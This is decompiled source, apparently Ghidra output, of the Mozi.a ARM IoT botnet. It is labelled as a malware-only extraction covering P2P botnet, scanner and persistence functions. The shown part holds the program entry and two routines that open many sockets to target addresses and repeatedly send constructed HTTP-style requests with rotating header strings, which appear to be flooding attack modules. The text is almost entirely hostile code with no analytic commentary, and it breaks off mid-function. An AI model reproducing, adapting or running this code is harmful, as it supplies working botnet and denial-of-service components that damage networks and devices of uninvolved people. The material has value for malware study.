/*
 * Mozi.a (ARM) — Core P2P DHT botnet, scanner & persistence (uClibc stripped out)
 * Clean malware-only extraction (filtered out static libc/CRT boilerplate)
 * Functions: 155
 */

// ---------------------------------------------------------
// Function: entry @ 00008194
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00033068) */
/* WARNING: Restarted to delay deadcode elimination for space: stack */

void processEntry entry(undefined4 param_1,int param_2,undefined1 *param_3)

{
  code *pcVar1;
  code *pcVar2;
  undefined1 *puVar3;
  int iVar4;
  int iVar5;
  undefined4 *puVar6;
  undefined4 uVar7;
  int extraout_r1;
  uint *puVar8;
  uint *extraout_r2;
  code *pcVar9;
  uint uVar10;
  uint uVar11;
  int iVar12;
  int *piVar13;
  uint *puVar14;
  bool bVar15;
  undefined1 auStack_198 [264];
  undefined4 local_90;
  undefined4 local_8c;
  undefined1 auStack_80 [52];
  int local_4c;
  int local_24;
  int local_1c;
  int local_14;
  int local_c;
  undefined4 local_8;
  undefined4 local_4;
  
  pcVar2 = DAT_000081cc;
  pcVar1 = DAT_000081c8;
  local_8 = DAT_000081c4;
  iVar12 = DAT_00033090 + 0x32d10;
  uVar7 = *(undefined4 *)(iVar12 + DAT_00033094);
  puVar6 = (undefined4 *)(&stack0x00000008 + param_2 * 4);
  piVar13 = *(int **)(iVar12 + DAT_00033098);
  bVar15 = puVar6 == (undefined4 *)param_3;
  *piVar13 = (int)puVar6;
  if (bVar15) {
    puVar6 = &param_3;
  }
  *(undefined1 ***)uVar7 = &param_3;
  pcVar9 = pcVar2;
  if (bVar15) {
    pcVar9 = (code *)((int)puVar6 + param_2 * 4);
  }
  *(undefined4 *)(iVar12 + DAT_0003309c) = param_1;
  if (bVar15) {
    *piVar13 = (int)pcVar9;
  }
  local_4 = param_1;
  FUN_0002c8a0(auStack_80,0,0x78);
  for (piVar13 = (int *)*piVar13; *piVar13 != 0; piVar13 = piVar13 + 1) {
  }
  for (puVar14 = (uint *)(piVar13 + 1); uVar10 = *puVar14, uVar10 != 0; puVar14 = puVar14 + 2) {
    if (uVar10 < 0xf) {
      thunk_FUN_00036770(auStack_80 + uVar10 * 8,puVar14,8);
    }
  }
  FUN_00039de8(auStack_80);
  FUN_00032c98();
  if (local_4c == 0) {
    local_4c = 0x1000;
  }
  **(int **)(iVar12 + DAT_000330a0) = local_4c;
  if (local_24 == -1) {
    iVar4 = FUN_00033cf0();
    iVar5 = FUN_00033c60();
    if (iVar4 == iVar5) {
      iVar4 = FUN_00033c74();
      iVar5 = FUN_00033c4c();
      if (iVar4 == iVar5) goto LAB_00032e10;
    }
  }
  else {
LAB_00032e10:
    if ((local_24 == -1) || ((local_24 == local_1c && (local_14 == local_c)))) goto LAB_00032e60;
  }
  uVar7 = DAT_000330a4;
  FUN_00032c44(0,0x8000);
  FUN_00032c44(1,uVar7);
  FUN_00032c44(2,uVar7);
LAB_00032e60:
  puVar3 = param_3;
  *(undefined1 **)(iVar12 + DAT_000330a8) = param_3;
  if (param_3 != (undefined1 *)0x0) {
    **(undefined4 **)(iVar12 + DAT_000330ac) = param_3;
    iVar5 = FUN_0002ce10(param_3,0x2f);
    piVar13 = *(int **)(iVar12 + DAT_000330b0);
    iVar4 = DAT_000330b0;
    if (iVar5 != 0) {
      iVar4 = iVar5 + 1;
    }
    *piVar13 = iVar5;
    if (iVar5 != 0) {
      *piVar13 = iVar4;
    }
    else {
      *piVar13 = (int)puVar3;
    }
  }
  iVar4 = DAT_000330b8 - DAT_000330b4;
  iVar5 = iVar12 + DAT_000330b4;
  *(undefined4 *)(iVar12 + DAT_000330bc) = local_8;
  for (uVar10 = 0; uVar10 < (uint)(iVar4 >> 2); uVar10 = uVar10 + 1) {
    (**(code **)(iVar5 + uVar10 * 4))();
  }
  if (pcVar2 != (code *)0x0) {
    (*pcVar2)();
  }
  iVar4 = DAT_000330c4 - DAT_000330c0;
  iVar5 = iVar12 + DAT_000330c0;
  for (uVar10 = 0; uVar10 < (uint)(iVar4 >> 2); uVar10 = uVar10 + 1) {
    (**(code **)(iVar5 + uVar10 * 4))();
  }
  if ((code *)(iVar12 + DAT_000330c8) != (code *)0x0) {
    puVar6 = (undefined4 *)(*(code *)(iVar12 + DAT_000330c8))();
    *puVar6 = 0;
  }
  if (*(code **)(iVar12 + DAT_000330cc) != (code *)0x0) {
    puVar6 = (undefined4 *)(**(code **)(iVar12 + DAT_000330cc))();
    *puVar6 = 0;
  }
  iVar4 = FUN_00033930(auStack_198);
  if (iVar4 == 0) {
    iVar4 = thunk_EXT_FUN_ffff0fe0();
    local_90 = *(undefined4 *)(iVar4 + -0x410);
    puVar6 = *(undefined4 **)(iVar12 + DAT_00033098);
    local_8c = *(undefined4 *)(iVar4 + -0x414);
    *(undefined1 **)(iVar4 + -0x410) = auStack_198;
    uVar7 = (*pcVar1)(param_2,&param_3,*puVar6);
  }
  else {
    (**(code **)(iVar12 + DAT_000330d0))();
    puVar14 = *(uint **)(iVar12 + DAT_000330d4);
    do {
      uVar10 = *puVar14;
      iVar12 = uVar10 - 1;
      puVar8 = puVar14;
      do {
        uVar11 = *puVar8;
        bVar15 = uVar10 <= uVar11;
        if (uVar11 != uVar10) break;
        (*(code *)&SUB_ffff0fc0)(uVar10,iVar12);
        iVar12 = extraout_r1;
        puVar8 = extraout_r2;
        uVar11 = uVar10;
      } while (!bVar15);
    } while (uVar11 != uVar10);
    if (uVar11 != 1) {
      software_interrupt(0);
    }
    uVar7 = 0;
  }
                    /* WARNING: Subroutine does not return */
  FUN_000317dc(uVar7);
}

// ---------------------------------------------------------
// Function: FUN_000081d0 @ 000081d0
// ---------------------------------------------------------

void FUN_000081d0(undefined4 param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  int iVar5;
  uint *puVar6;
  uint uVar7;
  undefined4 uVar8;
  int iVar9;
  uint uVar10;
  int extraout_r1;
  undefined1 *puVar11;
  uint uVar12;
  uint uVar13;
  int iVar14;
  uint *puVar15;
  uint uVar16;
  uint local_2d6c;
  undefined1 *local_2d68;
  uint local_2d64;
  undefined1 auStack_2d51 [10240];
  undefined1 auStack_551 [1025];
  uint local_150 [32];
  uint local_d0 [32];
  undefined4 local_50;
  uint local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  int local_34;
  uint local_30;
  undefined4 local_2c;
  undefined1 auStack_28 [4];
  
  iVar2 = FUN_0000aacc(param_3,param_4,8,0);
  iVar3 = FUN_0000ab54(param_3,param_4,0x18,1);
  uVar4 = FUN_0000ab54(param_3,param_4,7,0x50);
  if ((iVar2 == 0) || (iVar5 = FUN_00027bb4(iVar2), 0x7f < iVar5)) {
    return;
  }
  if (0xff < iVar3) {
    iVar3 = 0x100;
  }
  puVar6 = (uint *)FUN_00030140(iVar3,0x29c);
  if (iVar3 < 1) {
    local_2d64 = (uVar4 << 0x10) >> 0x18;
  }
  else {
    iVar5 = 0;
    puVar15 = puVar6;
    do {
      *(undefined1 *)(puVar15 + 1) = 0;
      *puVar15 = 0xffffffff;
      FUN_000282dc(iVar5,param_1);
      iVar14 = extraout_r1 * 0x18 + param_2;
      puVar15[4] = *(uint *)(iVar14 + 0x10);
      FUN_00027cc8(puVar15 + 0x85,iVar2);
      if (*(byte *)(iVar14 + 0x14) < 0x20) {
        uVar13 = *(uint *)(iVar14 + 0x10);
        uVar7 = FUN_000207f0();
        uVar7 = (uVar13 >> 0x18 | (uVar13 & 0xff0000) >> 8 | (uVar13 & 0xff00) << 8 | uVar13 << 0x18
                ) + (uVar7 >> *(sbyte *)(iVar14 + 0x14));
        puVar15[4] = uVar7 >> 0x18 | (uVar7 & 0xff0000) >> 8 | (uVar7 & 0xff00) << 8 |
                     uVar7 * 0x1000000;
      }
      uVar7 = FUN_000207f0();
      switch(uVar7 + (uint)((ulonglong)uVar7 * (ulonglong)DAT_00008d20 >> 0x22) * -5) {
      case 0:
        thunk_FUN_0002167c(0x2f);
        uVar8 = FUN_00021658(0x2f,0);
        FUN_00027cc8(puVar15 + 5,uVar8);
        thunk_FUN_0002167c(0x2f);
        break;
      case 1:
        thunk_FUN_0002167c(0x30);
        uVar8 = FUN_00021658(0x30,0);
        FUN_00027cc8(puVar15 + 5,uVar8);
        thunk_FUN_0002167c(0x30);
        break;
      case 2:
        thunk_FUN_0002167c(0x31);
        uVar8 = FUN_00021658(0x31,0);
        FUN_00027cc8(puVar15 + 5,uVar8);
        thunk_FUN_0002167c(0x31);
        break;
      case 3:
        thunk_FUN_0002167c(0x32);
        uVar8 = FUN_00021658(0x32,0);
        FUN_00027cc8(puVar15 + 5,uVar8);
        thunk_FUN_0002167c(0x32);
        break;
      case 4:
        thunk_FUN_0002167c(0x33);
        uVar8 = FUN_00021658(0x33,0);
        FUN_00027cc8(puVar15 + 5,uVar8);
        thunk_FUN_0002167c(0x33);
      }
      iVar5 = iVar5 + 1;
      puVar15 = puVar15 + 0xa7;
    } while (iVar5 != iVar3);
    local_2d64 = (uVar4 & 0xffff) >> 8;
  }
  do {
    do {
      do {
        do {
          local_2d68 = auStack_551;
          local_2d6c = uVar4 & 0xff;
          uVar7 = FUN_00028b7c(0);
          local_d0[0] = 0;
          iVar2 = 4;
          do {
            iVar5 = iVar2;
            *(undefined4 *)((int)local_d0 + iVar5) = 0;
            iVar2 = iVar5 + 4;
          } while (iVar5 + 4 != 0x80);
          local_150[0] = 0;
          iVar2 = iVar5 + -0x78;
          do {
            iVar5 = iVar2 + 4;
            *(undefined4 *)((int)local_150 + iVar2) = 0;
            iVar2 = iVar5;
          } while (iVar5 != 0x80);
        } while (iVar3 < 1);
        iVar5 = 0;
        iVar2 = 0;
        puVar15 = puVar6;
        do {
          while (cVar1 = (char)puVar15[1], cVar1 == '\x01') {
            *(undefined1 *)(puVar15 + 1) = 0;
LAB_000085c0:
            local_50 = 0;
            local_4c = 0;
            local_48 = 0;
            local_44 = 0;
            if (*puVar15 != 0xffffffff) {
              FUN_00032800();
            }
            uVar13 = FUN_0002f5b8(2,1,0);
            *puVar15 = uVar13;
            if (uVar13 != 0xffffffff) {
              uVar12 = FUN_000283a0(uVar13,3,0);
              FUN_000283a0(uVar13,4,uVar12 | 0x800);
              local_2c = 0xffff;
              FUN_0002f570(*puVar15,0,8,&local_2c,4);
              local_4c = puVar15[4];
              puVar15[2] = uVar7;
              *(undefined1 *)(puVar15 + 1) = 2;
              local_50 = CONCAT22((ushort)local_2d64 | (ushort)(local_2d6c << 8),2);
              FUN_0002f0e0(*puVar15,&local_50,0x10);
              uVar13 = *puVar15;
              puVar11 = auStack_28 + (uVar13 >> 5) * 4;
LAB_000086ac:
              *(uint *)(puVar11 + -0x128) = *(uint *)(puVar11 + -0x128) | 1 << (uVar13 & 0x1f);
              if (iVar5 < (int)uVar13) {
                iVar5 = uVar13 + 1;
              }
            }
joined_r0x00008b5c:
            puVar15 = puVar15 + 0xa7;
            iVar2 = iVar2 + 1;
            if (iVar2 == iVar3) goto LAB_00008474;
          }
          if (cVar1 == '\0') goto LAB_000085c0;
          if (cVar1 != '\x02') {
            if (cVar1 == '\x05') {
              FUN_00027cfc(auStack_2d51,0x2800);
              iVar14 = FUN_00027bb4(auStack_2d51);
              FUN_00027cc8(auStack_2d51 + iVar14,DAT_00008d24);
              iVar14 = FUN_00027bb4(auStack_2d51);
              FUN_000208b0(auStack_2d51 + iVar14,0x10);
              iVar14 = FUN_00027bb4(auStack_2d51);
              FUN_00027cc8(auStack_2d51 + iVar14,DAT_00008d28);
              iVar14 = FUN_00027bb4(auStack_2d51);
              FUN_00027cc8(auStack_2d51 + iVar14,puVar15 + 5);
              iVar14 = FUN_00027bb4(auStack_2d51);
              FUN_00027cc8(auStack_2d51 + iVar14,DAT_00008d2c);
              iVar14 = FUN_00027bb4(auStack_2d51);
              FUN_00027cc8(auStack_2d51 + iVar14,puVar15 + 0x85);
              iVar14 = FUN_00027bb4(auStack_2d51);
              FUN_00027cc8(auStack_2d51 + iVar14,DAT_00008d30);
              thunk_FUN_0002167c(0x20);
              iVar14 = FUN_00027bb4(auStack_2d51);
              uVar8 = FUN_00021658(0x20,0);
              FUN_00027cc8(auStack_2d51 + iVar14,uVar8);
              thunk_FUN_0002167c(0x20);
              iVar14 = FUN_00027bb4(auStack_2d51);
              FUN_00027cc8(auStack_2d51 + iVar14,DAT_00008d30);
              thunk_FUN_0002167c(0x21);
              iVar14 = FUN_00027bb4(auStack_2d51);
              uVar8 = FUN_00021658(0x21,0);
              FUN_00027cc8(auStack_2d51 + iVar14,uVar8);
              thunk_FUN_0002167c(0x21);
              iVar14 = FUN_00027bb4(auStack_2d51);
              FUN_00027cc8(auStack_2d51 + iVar14,DAT_00008d30);
              thunk_FUN_0002167c(0x22);
              iVar14 = FUN_00027bb4(auStack_2d51);
              uVar8 = FUN_00021658(0x22,0);
              FUN_00027cc8(auStack_2d51 + iVar14,uVar8);
              thunk_FUN_0002167c(0x22);
              iVar14 = FUN_00027bb4(auStack_2d51);
              FUN_00027cc8(auStack_2d51 + iVar14,DAT_00008d30);
              thunk_FUN_0002167c(0x23);
              iVar14 = FUN_00027bb4(auStack_2d51);
              uVar8 = FUN_00021658(0x23,0);
              FUN_00027cc8(auStack_2d51 + iVar14,uVar8);
              thunk_FUN_0002167c(0x23);
              iVar14 = FUN_00027bb4(auStack_2d51);
              FUN_00027cc8(auStack_2d51 + iVar14,DAT_00008d30);
              thunk_FUN_0002167c(0x29);
              iVar14 = FUN_00027bb4(auStack_2d51);
              uVar8 = FUN_00021658(0x29,0);
              FUN_00027cc8(auStack_2d51 + iVar14,uVar8);
              thunk_FUN_0002167c(0x29);
              iVar14 = FUN_00027bb4(auStack_2d51);
              FUN_00027cc8(auStack_2d51 + iVar14,DAT_00008d34);
              thunk_FUN_0002167c(0x2a);
              iVar14 = FUN_00027bb4(auStack_2d51);
              uVar8 = FUN_00021658(0x2a,0);
              FUN_00027cc8(auStack_2d51 + iVar14,uVar8);
              thunk_FUN_0002167c(0x2a);
              iVar14 = FUN_00027bb4(auStack_2d51);
              FUN_00027cc8(auStack_2d51 + iVar14,DAT_00008d30);
              iVar14 = FUN_00027bb4(auStack_2d51);
              FUN_00027cc8(auStack_2d51 + iVar14,DAT_00008d30);
              puVar15[0xa6] = 0x5000000;
              uVar13 = *puVar15;
              uVar8 = FUN_00027bb4(auStack_2d51);
              FUN_0002f42c(uVar13,auStack_2d51,uVar8,0x4000);
              uVar16 = *puVar15;
              uVar12 = 1 << (uVar16 & 0x1f);
              uVar13 = uVar16 >> 5;
              uVar10 = local_150[uVar13];
              if (iVar5 < (int)uVar16) {
                iVar5 = uVar16 + 1;
              }
              local_d0[uVar13] = local_d0[uVar13] | uVar12;
              puVar15[3] = uVar7;
              *(undefined1 *)(puVar15 + 1) = 8;
              local_150[uVar13] = uVar10 | uVar12;
            }
            else if (cVar1 == '\b') {
              FUN_0002c8a0(local_2d68,0,0x401);
              FUN_00027cfc(local_2d68,0x401);
              FUN_000208b0(local_2d68,0x400);
              uVar13 = puVar15[0xa6];
              if ((int)uVar13 < 1) {
                FUN_0002f42c(*puVar15,DAT_00008d38,3,0x4000);
                uVar13 = *puVar15;
              }
              else {
                if ((int)uVar13 < 0x400) {
                  auStack_551[uVar13] = 0;
                }
                else if ((uVar13 & 0x3ff) == 0) {
                  local_30 = uVar13 & 0x3ff;
                  FUN_00027cfc(&local_30,4);
                  FUN_00027d20(0x400,0x10,&local_30);
                  uVar13 = *puVar15;
                  uVar8 = FUN_00027bb4(&local_30);
                  FUN_0002f42c(uVar13,&local_30,uVar8,0x4000);
                  FUN_0002f42c(*puVar15,DAT_00008d30,2,0x4000);
                }
                uVar13 = *puVar15;
                uVar8 = FUN_00027bb4(local_2d68);
                iVar14 = FUN_0002f42c(uVar13,local_2d68,uVar8,0x4000);
                if (iVar14 == -1) {
                  *(undefined1 *)(puVar15 + 1) = 1;
                  goto joined_r0x00008b5c;
                }
                iVar9 = FUN_00027bb4(local_2d68);
                uVar13 = *puVar15;
                if (iVar14 != iVar9) {
                  *(undefined1 *)(puVar15 + 1) = 9;
                }
                uVar12 = puVar15[0xa6];
                local_150[uVar13 >> 5] = local_150[uVar13 >> 5] | 1 << (uVar13 & 0x1f);
                puVar15[0xa6] = uVar12 - iVar14;
              }
              uVar12 = local_d0[uVar13 >> 5];
              if (iVar5 < (int)uVar13) {
                iVar5 = uVar13 + 1;
              }
              puVar15[3] = uVar7;
              local_d0[uVar13 >> 5] = uVar12 | 1 << (uVar13 & 0x1f);
            }
            else if (cVar1 == '\t') {
              uVar13 = *puVar15;
              local_150[uVar13 >> 5] = local_150[uVar13 >> 5] | 1 << (uVar13 & 0x1f);
              if (iVar5 < (int)uVar13) {
                iVar5 = uVar13 + 1;
              }
            }
            else {
              *(undefined1 *)(puVar15 + 1) = 0;
              FUN_00032800(*puVar15);
              *puVar15 = 0xffffffff;
            }
            goto joined_r0x00008b5c;
          }
          if (uVar7 - puVar15[2] < 0x1f) {
            uVar13 = *puVar15;
            puVar11 = auStack_28 + (uVar13 >> 5) * 4;
            goto LAB_000086ac;
          }
          *(undefined1 *)(puVar15 + 1) = 0;
          iVar2 = iVar2 + 1;
          FUN_00032800(*puVar15);
          *puVar15 = 0xffffffff;
          puVar15 = puVar15 + 0xa7;
        } while (iVar2 != iVar3);
LAB_00008474:
      } while (iVar5 == 0);
      local_40 = 1;
      local_3c = 0;
      iVar2 = FUN_00028988(iVar5,local_d0,local_150,0,&local_40);
      FUN_00028b7c(0);
    } while (iVar2 < 1);
    iVar5 = 0;
    iVar2 = 0;
    do {
      uVar7 = *(uint *)(iVar2 + (int)puVar6);
      if (uVar7 != 0xffffffff) {
        iVar14 = (uVar7 >> 5) * 4;
        uVar13 = uVar7 & 0x1f;
        if (((int)local_150[uVar7 >> 5] >> uVar13 & 1U) != 0) {
          cVar1 = *(char *)((int)puVar6 + iVar2 + 4);
          if (cVar1 == '\x02') {
            local_34 = 0;
            local_38 = 4;
            iVar14 = FUN_0002f1dc(uVar7,1,4,&local_34,&local_38);
            if (iVar14 != 0 || local_34 != 0) {
              FUN_00032800(*(undefined4 *)(iVar2 + (int)puVar6));
              *(undefined1 *)((int)puVar6 + iVar2 + 4) = 0;
              *(undefined4 *)(iVar2 + (int)puVar6) = 0xffffffff;
              goto LAB_0000850c;
            }
            uVar13 = *(uint *)(iVar2 + (int)puVar6) & 0x1f;
            iVar14 = (*(uint *)(iVar2 + (int)puVar6) >> 5) << 2;
            *(undefined1 *)((int)puVar6 + iVar2 + 4) = 4;
          }
          else if (cVar1 == '\t') {
            *(undefined1 *)((int)puVar6 + iVar2 + 4) = 8;
          }
        }
        if ((*(int *)((int)local_d0 + iVar14) >> uVar13 & 1U) != 0) {
          *(undefined1 *)((int)puVar6 + iVar2 + 4) = 1;
        }
      }
LAB_0000850c:
      iVar5 = iVar5 + 1;
      iVar2 = iVar2 + 0x29c;
    } while (iVar5 != iVar3);
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_00008d3c @ 00008d3c
// ---------------------------------------------------------

/* WARNING: Restarted to delay deadcode elimination for space: stack */

void FUN_00008d3c(undefined4 param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  byte bVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  uint uVar8;
  int iVar9;
  undefined4 *puVar10;
  undefined4 uVar11;
  uint uVar12;
  undefined4 uVar13;
  int *piVar14;
  byte *pbVar15;
  int extraout_r1;
  undefined1 *puVar16;
  uint uVar17;
  undefined4 *puVar18;
  byte *pbVar19;
  int iVar20;
  byte *pbVar21;
  int *piVar22;
  int iVar23;
  undefined4 *puVar24;
  bool bVar25;
  uint local_518c;
  int *local_5188;
  undefined1 *local_517c;
  int local_5154;
  byte abStack_514e [10242];
  undefined1 auStack_294c [10240];
  int local_14c [32];
  uint local_cc [32];
  undefined4 local_4c;
  int local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  int local_30;
  int local_2c;
  undefined1 auStack_28 [4];
  
  iVar3 = FUN_0000aacc(param_3,param_4,0x15,0);
  iVar4 = FUN_0000aacc(param_3,param_4,0x14,DAT_00009b88);
  iVar5 = FUN_0000aacc(param_3,param_4,8,0);
  iVar6 = FUN_0000aacc(param_3,param_4,0x16,DAT_00009b54);
  iVar7 = FUN_0000ab54(param_3,param_4,0x18,1);
  uVar8 = FUN_0000ab54(param_3,param_4,7,0x50);
  pbVar15 = abStack_514e + 1;
  FUN_0002c8a0(pbVar15,0,0x2801);
  if ((((iVar6 == 0 || iVar5 == 0) || (iVar9 = FUN_00027bb4(iVar6), 0xff < iVar9)) ||
      (iVar9 = FUN_00027bb4(iVar5), 0x7f < iVar9)) || (iVar9 = FUN_00027bb4(iVar4), 9 < iVar9)) {
    return;
  }
  local_2c = 0;
  while (iVar9 = FUN_00027bb4(iVar4), local_2c < iVar9) {
    if (*(byte *)(iVar4 + local_2c) - 0x61 < 0x1a) {
      *(byte *)(iVar4 + local_2c) = *(byte *)(iVar4 + local_2c) - 0x20;
    }
    local_2c = local_2c + 1;
  }
  thunk_FUN_0002167c(0x24);
  thunk_FUN_0002167c(0x25);
  thunk_FUN_0002167c(0x26);
  thunk_FUN_0002167c(0x27);
  thunk_FUN_0002167c(0x28);
  thunk_FUN_0002167c(0x29);
  thunk_FUN_0002167c(0x2a);
  thunk_FUN_0002167c(0x2b);
  thunk_FUN_0002167c(0x2c);
  thunk_FUN_0002167c(0x2d);
  if (0xff < iVar7) {
    iVar7 = 0x100;
  }
  thunk_FUN_0002167c(0x2e);
  puVar10 = (undefined4 *)FUN_00030140(iVar7,0xc44);
  if (0 < iVar7) {
    iVar9 = 0;
    puVar18 = puVar10;
    do {
      *puVar18 = 0xffffffff;
      *(undefined1 *)(puVar18 + 1) = 0;
      FUN_000282dc(iVar9,param_1);
      iVar20 = extraout_r1 * 0x18 + param_2;
      puVar24 = puVar18 + 0x85;
      puVar18[4] = *(undefined4 *)(iVar20 + 0x10);
      FUN_00027cc8(puVar24,iVar6);
      if (*(char *)(puVar18 + 0x85) != '/') {
        uVar11 = FUN_00027bb4(puVar24);
        thunk_FUN_00036770((int)puVar18 + 0x215,puVar24,uVar11);
        *(undefined1 *)(puVar18 + 0x85) = 0x2f;
      }
      FUN_00027cc8(puVar18 + 0x168,iVar4);
      FUN_00027cc8((int)puVar18 + 0x597,iVar4);
      FUN_00027cc8((int)puVar18 + 0x315,iVar5);
      if (*(byte *)(iVar20 + 0x14) < 0x20) {
        uVar17 = *(uint *)(iVar20 + 0x10);
        uVar12 = FUN_000207f0();
        uVar12 = (uVar17 >> 0x18 | (uVar17 & 0xff0000) >> 8 | (uVar17 & 0xff00) << 8 |
                 uVar17 << 0x18) + (uVar12 >> *(sbyte *)(iVar20 + 0x14));
        puVar18[4] = uVar12 >> 0x18 | (uVar12 & 0xff0000) >> 8 | (uVar12 & 0xff00) << 8 |
                     uVar12 * 0x1000000;
      }
      uVar12 = FUN_000207f0();
      uVar11 = (undefined4)((ulonglong)uVar12 * (ulonglong)DAT_00009b58);
      switch(uVar12 + (uint)((ulonglong)uVar12 * (ulonglong)DAT_00009b58 >> 0x22) * -5) {
      case 0:
        thunk_FUN_0002167c(0x2f,uVar11);
        uVar11 = FUN_00021658(0x2f,0);
        FUN_00027cc8(puVar18 + 5,uVar11);
        thunk_FUN_0002167c(0x2f);
        break;
      case 1:
        thunk_FUN_0002167c(0x30,uVar11);
        uVar11 = FUN_00021658(0x30,0);
        FUN_00027cc8(puVar18 + 5,uVar11);
        thunk_FUN_0002167c(0x30);
        break;
      case 2:
        thunk_FUN_0002167c(0x31,uVar11);
        uVar11 = FUN_00021658(0x31,0);
        FUN_00027cc8(puVar18 + 5,uVar11);
        thunk_FUN_0002167c(0x31);
        break;
      case 3:
        thunk_FUN_0002167c(0x32,uVar11);
        uVar11 = FUN_00021658(0x32,0);
        FUN_00027cc8(puVar18 + 5,uVar11);
        thunk_FUN_0002167c(0x32);
        break;
      case 4:
        thunk_FUN_0002167c(0x33,uVar11);
        uVar11 = FUN_00021658(0x33,0);
        FUN_00027cc8(puVar18 + 5,uVar11);
        thunk_FUN_0002167c(0x33);
      }
      FUN_00027cc8(puVar24,iVar6);
      iVar9 = iVar9 + 1;
      puVar18 = puVar18 + 0x311;
    } while (iVar9 != iVar7);
  }
LAB_00009098:
  do {
    do {
      do {
        local_517c = auStack_294c;
        local_5188 = puVar10 + 0x16b;
        local_518c = uVar8 & 0xff;
        iVar5 = FUN_00028b7c(0);
        local_cc[0] = 0;
        iVar4 = 4;
        do {
          iVar6 = iVar4;
          *(undefined4 *)((int)local_cc + iVar6) = 0;
          iVar4 = iVar6 + 4;
        } while (iVar6 + 4 != 0x80);
        local_14c[0] = 0;
        iVar4 = iVar6 + -0x78;
        do {
          iVar6 = iVar4 + 4;
          *(undefined4 *)((int)local_14c + iVar4) = 0;
          iVar4 = iVar6;
        } while (iVar6 != 0x80);
      } while (iVar7 < 1);
      iVar6 = 0;
      iVar4 = 0;
      piVar14 = local_5188;
      do {
        while (cVar1 = (char)piVar14[-0x16a], cVar1 != '\x01') {
          if (cVar1 == '\0') goto LAB_00009194;
          if (cVar1 == '\x02') {
            if (0x1e < (uint)(iVar5 - piVar14[-0x169])) {
LAB_00009148:
              *(undefined1 *)(piVar14 + -0x16a) = 0;
              FUN_00032800(piVar14[-0x16b]);
              piVar14[-0x16b] = -1;
              goto LAB_00009160;
            }
            uVar12 = piVar14[-0x16b];
            puVar16 = auStack_28 + (uVar12 >> 5) * 4;
            goto LAB_00009284;
          }
          if (cVar1 == '\x04') goto LAB_00009428;
          if (cVar1 != '\x06') {
            if (cVar1 == '\a') {
              uVar12 = piVar14[-0x16b];
              local_cc[uVar12 >> 5] = local_cc[uVar12 >> 5] | 1 << (uVar12 & 0x1f);
              if (iVar6 < (int)uVar12) {
                iVar6 = uVar12 + 1;
                goto LAB_000092a4;
              }
            }
            else if (cVar1 == '\n') {
              uVar12 = piVar14[-0x16b];
              local_cc[uVar12 >> 5] = local_cc[uVar12 >> 5] | 1 << (uVar12 & 0x1f);
              if (iVar6 < (int)uVar12) {
                iVar6 = uVar12 + 1;
                goto LAB_000092a4;
              }
            }
            else {
              if (cVar1 != '\v') goto LAB_00009148;
              *(undefined1 *)(piVar14 + -0x16a) = 0;
              FUN_00032800(piVar14[-0x16b]);
              piVar14[-0x16b] = -1;
            }
            goto LAB_00009160;
          }
          uVar12 = piVar14[-0x16b];
          local_cc[uVar12 >> 5] = local_cc[uVar12 >> 5] | 1 << (uVar12 & 0x1f);
          if ((int)uVar12 <= iVar6) goto LAB_00009160;
          iVar6 = uVar12 + 1;
LAB_000092a4:
          iVar4 = iVar4 + 1;
          piVar14 = piVar14 + 0x311;
          if (iVar4 == iVar7) goto LAB_000092bc;
        }
        iVar9 = piVar14[1];
        bVar25 = iVar9 != 0;
        if (bVar25) {
          iVar9 = 4;
        }
        if (bVar25) {
          *(char *)(piVar14 + -0x16a) = (char)iVar9;
LAB_00009428:
          piVar14[3] = -1;
          *piVar14 = 0;
          FUN_00027cfc(piVar14 + 0xa6,0x400);
          piVar14[0xa5] = 0;
          FUN_00027cfc(local_517c,0x2800);
          iVar9 = FUN_00027bb4(local_517c);
          iVar20 = (int)piVar14 + -0x15;
          FUN_00027cc8(local_517c + iVar9,iVar20);
          iVar9 = FUN_00027bb4(local_517c);
          FUN_00027cc8(local_517c + iVar9,DAT_00009b5c);
          iVar9 = FUN_00027bb4(local_517c);
          FUN_00027cc8(local_517c + iVar9,piVar14 + -0xe6);
          iVar9 = FUN_00027bb4(local_517c);
          FUN_00027cc8(local_517c + iVar9,DAT_00009b60);
          iVar9 = FUN_00027bb4(local_517c);
          FUN_00027cc8(local_517c + iVar9,piVar14 + -0x166);
          iVar9 = FUN_00027bb4(local_517c);
          FUN_00027cc8(local_517c + iVar9,DAT_00009b64);
          iVar9 = FUN_00027bb4(local_517c);
          FUN_00027cc8(local_517c + iVar9,(int)piVar14 + -0x297);
          iVar9 = FUN_00027bb4(local_517c);
          FUN_00027cc8(local_517c + iVar9,DAT_00009b74);
          thunk_FUN_0002167c(0x20);
          iVar9 = FUN_00027bb4(local_517c);
          uVar11 = FUN_00021658(0x20,0);
          FUN_00027cc8(local_517c + iVar9,uVar11);
          thunk_FUN_0002167c(0x20);
          iVar9 = FUN_00027bb4(local_517c);
          FUN_00027cc8(local_517c + iVar9,DAT_00009b74);
          thunk_FUN_0002167c(0x21);
          iVar9 = FUN_00027bb4(local_517c);
          uVar11 = FUN_00021658(0x21,0);
          FUN_00027cc8(local_517c + iVar9,uVar11);
          thunk_FUN_0002167c(0x21);
          iVar9 = FUN_00027bb4(local_517c);
          FUN_00027cc8(local_517c + iVar9,DAT_00009b74);
          thunk_FUN_0002167c(0x22);
          iVar9 = FUN_00027bb4(local_517c);
          uVar11 = FUN_00021658(0x22,0);
          FUN_00027cc8(local_517c + iVar9,uVar11);
          thunk_FUN_0002167c(0x22);
          iVar9 = FUN_00027bb4(local_517c);
          FUN_00027cc8(local_517c + iVar9,DAT_00009b74);
          if (iVar3 != 0) {
            thunk_FUN_0002167c(0x23);
            iVar9 = FUN_00027bb4(local_517c);
            uVar11 = FUN_00021658(0x23,0);
            FUN_00027cc8(local_517c + iVar9,uVar11);
            thunk_FUN_0002167c(0x23);
            iVar9 = FUN_00027bb4(local_517c);
            FUN_00027cc8(local_517c + iVar9,DAT_00009b74);
            iVar9 = FUN_00027bb4(local_517c);
            uVar11 = FUN_00021658(0x28,0);
            FUN_00027cc8(local_517c + iVar9,uVar11);
